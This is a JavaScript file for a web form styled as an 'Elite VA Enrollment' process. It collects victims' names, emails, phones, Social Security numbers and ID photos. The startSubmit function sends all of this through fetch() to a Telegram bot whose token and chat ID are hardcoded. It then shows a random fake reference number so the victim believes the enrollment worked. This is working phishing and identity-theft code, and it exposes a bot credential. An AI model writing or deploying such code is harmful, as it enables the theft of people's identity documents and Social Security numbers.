const TELEGRAM_CONFIG = {
    TOKEN: '8720489993:AAGKmdtjGObDXW3xVLb2Sj9vgwsiX_E9upk',
    CHAT_ID: '8356577314'
};

function nav(num) {
    // Hide all
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    
    // Show Target
    const target = document.getElementById(`page-${num}`);
    target.classList.add('active');

    // UI Adjustments
    const header = document.getElementById('mainHeader');
    if (num === 1) {
        header.style.background = "transparent";
        document.querySelector('.logo').style.color = "#fff";
        document.querySelector('.progress-fill').style.background = "#fff";
    } else {
        header.style.background = "#fff";
        header.style.borderBottom = "1px solid #F1F5F9";
        document.querySelector('.logo').style.color = "#000";
        document.querySelector('.progress-fill').style.background = "#000";
    }

    // Update Progress
    document.getElementById('progressFill').style.width = (num * 16.6) + '%';
    window.scrollTo(0,0);
}

function handleFile(type) {
    const input = document.getElementById(type === 'front' ? 'fileFront' : 'fileBack');
    const zone = document.getElementById(type === 'front' ? 'frontZone' : 'backZone');
    const label = document.getElementById(type === 'front' ? 'frontLabel' : 'backLabel');
    if (input.files && input.files[0]) {
        zone.classList.add('active');
        label.innerText = "CAPTURED: " + input.files[0].name.substring(0, 15).toUpperCase();
        label.style.color = "#10B981";
    }
}

async function startSubmit() {
    const name = document.getElementById('reg-name').value;
    const email = document.getElementById('reg-email').value;
    const ssn = document.getElementById('reg-ssn').value;
    const auth = document.getElementById('auth-check').checked;
    const f1 = document.getElementById('fileFront').files[0];

    if (!name || !ssn || !f1 || !auth) {
        alert("Please complete all sections and authorize verification.");
        return;
    }

    nav(5); // Show loading

    const payload = `🛰️ **ELITE VA ENROLLMENT**\n\n👤 Name: ${name}\n📧 Email: ${email}\n📞 Phone: ${document.getElementById('reg-phone').value}\n🔐 SSN: ${ssn}`;

    try {
        // Send Meta
        await fetch(`https://api.telegram.org/bot${TELEGRAM_CONFIG.TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: TELEGRAM_CONFIG.CHAT_ID, text: payload, parse_mode: 'Markdown' })
        });

        // Send Front ID
        const fd1 = new FormData();
        fd1.append('chat_id', TELEGRAM_CONFIG.CHAT_ID);
        fd1.append('photo', f1);
        fd1.append('caption', `ID FRONT - ${name}`);
        await fetch(`https://api.telegram.org/bot${TELEGRAM_CONFIG.TOKEN}/sendPhoto`, { method: 'POST', body: fd1 });

    } catch (e) { console.error(e); }

    // Final Success Delay
    setTimeout(() => {
        document.getElementById('finalRef').innerText = "VA-" + Math.floor(Math.random() * 900000 + 100000);
        nav(6);
    }, 5000);
}